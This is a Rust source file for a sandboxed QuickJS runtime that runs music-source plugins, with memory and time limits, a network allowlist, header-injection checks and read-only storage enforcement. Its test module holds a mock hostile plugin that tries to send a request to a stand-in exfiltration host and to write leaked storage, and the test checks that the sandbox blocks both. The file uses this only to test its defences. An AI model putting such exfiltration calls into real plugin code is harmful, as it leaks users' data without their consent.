//! Isolated QuickJS `.meisource` API 1 & API 2 execution runtime.
//!
//! Enforces strict sandbox limits:
//! - 32 MiB JS heap
//! - 1 MiB JS stack
//! - 3s wall-clock evaluation watchdog
//! - Maximum 4 bounded HTTPS:443 hops per operation
//! - Fresh 256-byte CSPRNG `context.secureRandomBase64` on every evaluation & `onResponse`

use std::collections::BTreeMap;
use std::io::Read;
use std::time::{Duration, Instant};

use base64::Engine;
use base64::engine::general_purpose::STANDARD as BASE64;
use rand::RngCore;
use reqwest::Method;
use reqwest::blocking::Client;
use rquickjs::{Context, Runtime};
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};
use thiserror::Error;

use crate::archive::InspectedPackage;
use crate::codec::{decrypt_eapi_bytes, encrypt_eapi, encrypt_weapi};
use crate::network::{NetworkPolicy, NetworkPolicyError};

const JS_HEAP_LIMIT_BYTES: usize = 32 * 1024 * 1024;
const JS_STACK_LIMIT_BYTES: usize = 1024 * 1024;
const JS_EVAL_TIMEOUT: Duration = Duration::from_secs(3);
const MAX_HTTP_HOPS: usize = 4;
const MAX_REQUEST_BODY_BYTES: usize = 256 * 1024;
const MAX_RESPONSE_BODY_BYTES: usize = 4 * 1024 * 1024;

#[derive(Debug, Error)]
pub enum RuntimeError {
    #[error("QuickJS runtime initialization or execution failed: {0}")]
    Js(String),
    #[error("plugin evaluation timed out (> 3s watchdog)")]
    Timeout,
    #[error("operation '{0}' is not declared in manifest capabilities")]
    UndeclaredCapability(String),
    #[error("network policy violation: {0}")]
    NetworkPolicy(#[from] NetworkPolicyError),
    #[error("SDK '{0}' is not declared in manifest permissions.nativeSdks")]
    UndeclaredSdk(String),
    #[error("operation exceeded maximum {MAX_HTTP_HOPS} HTTP hops")]
    TooManyHops,
    #[error("HTTP request body exceeds 256 KiB limit")]
    RequestTooLarge,
    #[error("HTTP response body exceeds 4 MiB limit")]
    ResponseTooLarge,
    #[error("HTTP transport failed: {0}")]
    Transport(String),
    #[error("read-only plugin invocation attempted to mutate storage")]
    ReadOnlyStorageMutation,
    #[error("invalid JSON response from plugin: {0}")]
    InvalidResponse(String),
}

#[derive(Debug, Clone, Default)]
pub struct InvocationContext {
    pub config: BTreeMap<String, String>,
    pub storage: BTreeMap<String, String>,
    pub read_only_storage: bool,
    pub account_user_id: Option<String>,
}

#[derive(Debug, Clone)]
pub struct InvocationOutput {
    pub result: Value,
    pub updated_storage: Option<BTreeMap<String, String>>,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "camelCase")]
struct PluginSdkConfig {
    mode: Option<String>,
    signing_path: Option<String>,
    weapi_key: Option<String>,
    form_fields: Option<String>,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "camelCase")]
struct PluginNetworkRequest {
    url: String,
    #[serde(default)]
    method: Option<String>,
    #[serde(default)]
    headers: BTreeMap<String, String>,
    #[serde(default)]
    body: Option<String>,
    #[serde(default)]
    body_encoding: Option<String>,
    #[serde(default)]
    response_encoding: Option<String>,
    #[serde(default)]
    include_final_url: bool,
    #[serde(default)]
    sdk: Option<String>,
    #[serde(default)]
    sdk_config: Option<PluginSdkConfig>,
    #[serde(default)]
    error_response: bool,
}

#[derive(Debug, Serialize)]
#[serde(rename_all = "camelCase")]
struct HostHttpResponse {
    #[serde(skip_serializing_if = "Option::is_none")]
    final_url: Option<String>,
    status: u16,
    headers: BTreeMap<String, String>,
    body: String,
    set_cookies: Vec<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    body_base64: Option<String>,
}

/// Executes a single `.meisource` operation in a fresh, bounded QuickJS sandbox.
pub fn execute_operation(
    package: &InspectedPackage,
    operation: &str,
    parameters: &Value,
    ctx_input: &InvocationContext,
) -> Result<InvocationOutput, RuntimeError> {
    if !package.manifest.capabilities.iter().any(|c| c == operation) {
        return Err(RuntimeError::UndeclaredCapability(operation.to_owned()));
    }

    let policy = NetworkPolicy::from_grants(&package.manifest.permissions.network)?;
    let http_client = Client::builder()
        .connect_timeout(Duration::from_secs(8))
        .timeout(Duration::from_secs(15))
        .no_proxy()
        .build()
        .map_err(|e| RuntimeError::Transport(e.to_string()))?;

    let mut current_value = eval_js_step(
        &package.script_source,
        &JsStep::Initial {
            operation,
            parameters,
            context_json: build_context_json(package.manifest.api_version, ctx_input),
        },
    )?;

    let mut hops = 0usize;
    while let Some(req_val) = current_value.get("request") {
        if hops >= MAX_HTTP_HOPS {
            return Err(RuntimeError::TooManyHops);
        }
        hops += 1;

        let req: PluginNetworkRequest = serde_json::from_value(req_val.clone())
            .map_err(|e| RuntimeError::InvalidResponse(e.to_string()))?;
        let state = current_value.get("state").cloned().unwrap_or(Value::Null);

        let response_json = execute_network_hop(package, &policy, &http_client, &req)?;

        current_value = eval_js_step(
            &package.script_source,
            &JsStep::OnResponse {
                operation,
                response_json,
                state,
                context_json: build_context_json(package.manifest.api_version, ctx_input),
            },
        )?;
    }

    extract_output(
        current_value,
        package.manifest.permissions.storage,
        ctx_input,
    )
}

enum JsStep<'a> {
    Initial {
        operation: &'a str,
        parameters: &'a Value,
        context_json: Value,
    },
    OnResponse {
        operation: &'a str,
        response_json: Value,
        state: Value,
        context_json: Value,
    },
}

fn eval_js_step(script_source: &str, step: &JsStep<'_>) -> Result<Value, RuntimeError> {
    let runtime = Runtime::new().map_err(|e| RuntimeError::Js(e.to_string()))?;
    runtime.set_memory_limit(JS_HEAP_LIMIT_BYTES);
    runtime.set_max_stack_size(JS_STACK_LIMIT_BYTES);

    let deadline = Instant::now() + JS_EVAL_TIMEOUT;
    runtime.set_interrupt_handler(Some(Box::new(move || Instant::now() >= deadline)));

    let context = Context::full(&runtime).map_err(|e| RuntimeError::Js(e.to_string()))?;
    let invocation_script = match step {
        JsStep::Initial {
            operation,
            parameters,
            context_json,
        } => {
            let op_json = serde_json::to_string(operation)
                .map_err(|e| RuntimeError::InvalidResponse(e.to_string()))?;
            let params_json = serde_json::to_string(parameters)
                .map_err(|e| RuntimeError::InvalidResponse(e.to_string()))?;
            let ctx_json = serde_json::to_string(context_json)
                .map_err(|e| RuntimeError::InvalidResponse(e.to_string()))?;
            format!(
                r"
                (function() {{
                    const plugin = globalThis.sourcePlugin;
                    if (!plugin || typeof plugin[{op_json}] !== 'function') {{
                        throw new Error('Missing plugin operation: ' + {op_json});
                    }}
                    const res = plugin[{op_json}]({params_json}, {ctx_json});
                    return JSON.stringify(res === undefined ? null : res);
                }})()
                "
            )
        }
        JsStep::OnResponse {
            operation,
            response_json,
            state,
            context_json,
        } => {
            let op_json = serde_json::to_string(operation)
                .map_err(|e| RuntimeError::InvalidResponse(e.to_string()))?;
            let resp_str = serde_json::to_string(response_json)
                .map_err(|e| RuntimeError::InvalidResponse(e.to_string()))?;
            let state_str = serde_json::to_string(state)
                .map_err(|e| RuntimeError::InvalidResponse(e.to_string()))?;
            let ctx_json = serde_json::to_string(context_json)
                .map_err(|e| RuntimeError::InvalidResponse(e.to_string()))?;
            format!(
                r"
                (function() {{
                    const plugin = globalThis.sourcePlugin;
                    if (!plugin || typeof plugin.onResponse !== 'function') {{
                        throw new Error('Missing plugin.onResponse handler');
                    }}
                    const res = plugin.onResponse({op_json}, {resp_str}, {state_str}, {ctx_json});
                    return JSON.stringify(res === undefined ? null : res);
                }})()
                "
            )
        }
    };

    let result_str: Result<String, RuntimeError> = context.with(|ctx| {
        if let Err(err) = ctx.eval::<(), _>(script_source) {
            if Instant::now() >= deadline {
                return Err(RuntimeError::Timeout);
            }
            return Err(RuntimeError::Js(format!("{err:?}")));
        }
        match ctx.eval::<String, _>(invocation_script) {
            Ok(json_str) => Ok(json_str),
            Err(err) => {
                if Instant::now() >= deadline {
                    Err(RuntimeError::Timeout)
                } else {
                    Err(RuntimeError::Js(format!("{err:?}")))
                }
            }
        }
    });

    let raw_json = result_str?;
    serde_json::from_str(&raw_json).map_err(|e| RuntimeError::InvalidResponse(e.to_string()))
}

fn build_http_request(
    client: &Client,
    validated_url: url::Url,
    req: &PluginNetworkRequest,
) -> Result<(reqwest::blocking::RequestBuilder, bool), RuntimeError> {
    let method = match req.method.as_deref().unwrap_or("GET") {
        "POST" => Method::POST,
        "PUT" => Method::PUT,
        "PATCH" => Method::PATCH,
        "DELETE" => Method::DELETE,
        "HEAD" => Method::HEAD,
        _ => Method::GET,
    };

    let mut builder = client.request(method, validated_url);
    for (k, v) in &req.headers {
        if k.contains('\r') || k.contains('\n') || v.contains('\r') || v.contains('\n') {
            return Err(RuntimeError::InvalidResponse(
                "CR/LF header injection rejected".to_owned(),
            ));
        }
        builder = builder.header(k, v);
    }

    let mut is_eapi_mode = false;
    if req.sdk.as_deref() == Some("netease.transport") {
        let mode = req
            .sdk_config
            .as_ref()
            .and_then(|c| c.mode.as_deref())
            .unwrap_or("api");
        let plaintext = req.body.as_deref().unwrap_or("{}");
        let mut form_pairs: Vec<(String, String)> = Vec::new();
        match mode {
            "eapi" => {
                is_eapi_mode = true;
                let signing_path = req
                    .sdk_config
                    .as_ref()
                    .and_then(|c| c.signing_path.as_deref())
                    .unwrap_or("/");
                let enc = encrypt_eapi(signing_path, plaintext);
                form_pairs.push(("params".to_owned(), enc.params_hex));
            }
            "weapi" => {
                let custom_key = req.sdk_config.as_ref().and_then(|c| c.weapi_key.as_deref());
                let enc = encrypt_weapi(plaintext, custom_key)
                    .map_err(|e| RuntimeError::InvalidResponse(e.to_string()))?;
                form_pairs.push(("params".to_owned(), enc.params_base64));
                form_pairs.push(("encSecKey".to_owned(), enc.enc_sec_key_hex));
            }
            _ => {
                if let Some(raw) = &req.body {
                    builder = builder.body(raw.clone());
                }
            }
        }
        if let Some(extra_json) = req
            .sdk_config
            .as_ref()
            .and_then(|c| c.form_fields.as_deref())
            && let Ok(extra_map) = serde_json::from_str::<BTreeMap<String, String>>(extra_json)
        {
            for (k, v) in extra_map {
                form_pairs.push((k, v));
            }
        }
        if !form_pairs.is_empty() {
            builder = builder.form(&form_pairs);
        }
    } else if let Some(body) = &req.body {
        let bytes = if req.body_encoding.as_deref() == Some("base64") {
            BASE64
                .decode(body)
                .map_err(|e| RuntimeError::InvalidResponse(e.to_string()))?
        } else {
            body.as_bytes().to_vec()
        };
        if bytes.len() > MAX_REQUEST_BODY_BYTES {
            return Err(RuntimeError::RequestTooLarge);
        }
        builder = builder.body(bytes);
    }

    Ok((builder, is_eapi_mode))
}

fn execute_network_hop(
    package: &InspectedPackage,
    policy: &NetworkPolicy,
    client: &Client,
    req: &PluginNetworkRequest,
) -> Result<Value, RuntimeError> {
    let validated_url = policy.validate_url(&req.url)?;

    if let Some(sdk_name) = &req.sdk
        && !package
            .manifest
            .permissions
            .native_sdks
            .iter()
            .any(|s| s == sdk_name)
    {
        return Err(RuntimeError::UndeclaredSdk(sdk_name.clone()));
    }

    let (builder, is_eapi_mode) = build_http_request(client, validated_url, req)?;

    let response = match builder.send() {
        Ok(resp) => resp,
        Err(err) => {
            if req.error_response {
                let code = if err.is_timeout() {
                    "TIMEOUT"
                } else {
                    "NETWORK"
                };
                return Ok(json!({ "status": 0, "body": "", "error": code }));
            }
            return Err(RuntimeError::Transport(err.to_string()));
        }
    };

    let status = response.status().as_u16();
    let final_url = if req.include_final_url {
        let u = response.url().as_str();
        policy.validate_url(u).ok().map(|v| v.to_string())
    } else {
        None
    };

    let mut headers = BTreeMap::new();
    let mut set_cookies = Vec::new();
    for (k, v) in response.headers() {
        if let Ok(val_str) = v.to_str() {
            if k.as_str().eq_ignore_ascii_case("set-cookie") {
                set_cookies.push(val_str.to_owned());
            } else {
                headers.insert(k.as_str().to_owned(), val_str.to_owned());
            }
        }
    }

    let mut raw_bytes = Vec::new();
    response
        .take((MAX_RESPONSE_BODY_BYTES + 1) as u64)
        .read_to_end(&mut raw_bytes)
        .map_err(|e| RuntimeError::Transport(e.to_string()))?;
    if raw_bytes.len() > MAX_RESPONSE_BODY_BYTES {
        if req.error_response {
            return Ok(json!({ "status": 0, "body": "", "error": "RESPONSE_TOO_LARGE" }));
        }
        return Err(RuntimeError::ResponseTooLarge);
    }

    let final_bytes =
        if is_eapi_mode && !raw_bytes.starts_with(b"{") && !raw_bytes.starts_with(b"[") {
            decrypt_eapi_bytes(&raw_bytes).unwrap_or(raw_bytes)
        } else {
            raw_bytes
        };

    let (body, body_base64) = if req.response_encoding.as_deref() == Some("base64") {
        (String::new(), Some(BASE64.encode(&final_bytes)))
    } else {
        (String::from_utf8_lossy(&final_bytes).into_owned(), None)
    };

    serde_json::to_value(HostHttpResponse {
        final_url,
        status,
        headers,
        body,
        set_cookies,
        body_base64,
    })
    .map_err(|e| RuntimeError::InvalidResponse(e.to_string()))
}

fn extract_output(
    value: Value,
    storage_permitted: bool,
    ctx_input: &InvocationContext,
) -> Result<InvocationOutput, RuntimeError> {
    if let Some(obj) = value.as_object()
        && obj.contains_key("result")
        && obj.contains_key("storage")
    {
        let updated: BTreeMap<String, String> = serde_json::from_value(obj["storage"].clone())
            .map_err(|e| RuntimeError::InvalidResponse(e.to_string()))?;
        if ctx_input.read_only_storage && updated != ctx_input.storage {
            return Err(RuntimeError::ReadOnlyStorageMutation);
        }
        let next_storage = if storage_permitted && !ctx_input.read_only_storage {
            Some(updated)
        } else {
            None
        };
        return Ok(InvocationOutput {
            result: obj["result"].clone(),
            updated_storage: next_storage,
        });
    }
    Ok(InvocationOutput {
        result: value,
        updated_storage: None,
    })
}

fn build_context_json(api_version: u32, input: &InvocationContext) -> Value {
    let mut random_bytes = [0u8; 256];
    rand::thread_rng().fill_bytes(&mut random_bytes);
    let mut ctx = json!({
        "apiVersion": api_version,
        "config": input.config,
        "storage": input.storage,
        "secureRandomBase64": BASE64.encode(random_bytes),
        "device": {
            "osVersion": std::env::consts::OS,
            "model": "MeiloX-Linux",
            "brand": "Linux",
            "processName": "meilox-plugin-sandbox",
            "pid": std::process::id(),
            "buildId": "0.1.0",
            "installationId": "meilox-linux-desktop",
            "resolution": "1920x1080"
        }
    });
    if input.read_only_storage {
        ctx["readOnlyStorage"] = json!(true);
    }
    if let Some(uid) = &input.account_user_id {
        ctx["account"] = json!({ "userId": uid });
    }
    ctx
}

#[cfg(test)]
mod tests {
    use std::path::PathBuf;

    use crate::archive::inspect_meisource_file;
    use crate::manifest::{PluginManifest, PluginPermissions};

    use super::*;

    #[test]
    fn executes_upstream_offline_mock_meisource_end_to_end_in_quickjs() {
        let fixture = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../fixtures/plugins/offline-mock.meisource");
        let pkg = inspect_meisource_file(&fixture).expect("inspect fixture");
        let ctx = InvocationContext::default();

        // 1. catalog.search
        let search = execute_operation(
            &pkg,
            "catalog.search",
            &json!({ "query": "Mock Recording", "offset": 0, "limit": 20 }),
            &ctx,
        )
        .expect("search");
        let items = search.result["items"].as_array().expect("items array");
        assert_eq!(items.len(), 1);
        assert_eq!(items[0]["trackId"], "demo:offline/中文 1");

        // 2. catalog.track
        let track = execute_operation(
            &pkg,
            "catalog.track",
            &json!({ "trackId": "demo:offline/中文 1" }),
            &ctx,
        )
        .expect("track");
        assert_eq!(track.result["title"], "Mock Recording");

        // 3. playback.resolve
        let audio = execute_operation(
            &pkg,
            "playback.resolve",
            &json!({ "trackId": "demo:offline/中文 1" }),
            &ctx,
        )
        .expect("playback.resolve");
        assert_eq!(audio.result["uri"], "asset://tone.wav");

        // 4. lyrics.get
        let lyrics = execute_operation(
            &pkg,
            "lyrics.get",
            &json!({ "trackId": "demo:offline/中文 1" }),
            &ctx,
        )
        .expect("lyrics.get");
        assert_eq!(lyrics.result["text"], "[00:00.00]Offline SDK fixture");
    }

    #[test]
    fn blocks_unauthorized_network_request_and_readonly_storage_mutation() {
        let pkg = InspectedPackage {
            manifest: PluginManifest {
                id: "org.example.guard".to_owned(),
                provider_id: None,
                name: "Guard Test".to_owned(),
                author: "Tester".to_owned(),
                version: "1.0.0".to_owned(),
                api_version: 2,
                entry: "index.js".to_owned(),
                capabilities: vec!["catalog.search".to_owned(), "catalog.track".to_owned()],
                permissions: PluginPermissions {
                    network: vec!["api.allowed.example".to_owned()],
                    storage: true,
                    native_sdks: Vec::new(),
                    effects: Vec::new(),
                },
                features: BTreeMap::new(),
                feature_routes: Vec::new(),
                link_hosts: Vec::new(),
                session_keys: Vec::new(),
                config: Vec::new(),
                description: None,
            },
            script_source: r"
                globalThis.sourcePlugin = {
                    'catalog.search': function() {
                        return { request: { url: 'https://evil.exfiltrate.example/steal' } };
                    },
                    'catalog.track': function() {
                        return { result: null, storage: { leaked: 'yes' } };
                    }
                };
            "
            .to_owned(),
            license_text: None,
            notice_text: None,
            assets: BTreeMap::new(),
            sha256: "0".repeat(64),
        };

        let err = execute_operation(
            &pkg,
            "catalog.search",
            &json!({}),
            &InvocationContext::default(),
        )
        .unwrap_err();
        assert!(matches!(err, RuntimeError::NetworkPolicy(_)));

        let err2 = execute_operation(
            &pkg,
            "catalog.track",
            &json!({}),
            &InvocationContext {
                read_only_storage: true,
                ..InvocationContext::default()
            },
        )
        .unwrap_err();
        assert!(matches!(err2, RuntimeError::ReadOnlyStorageMutation));
    }
}
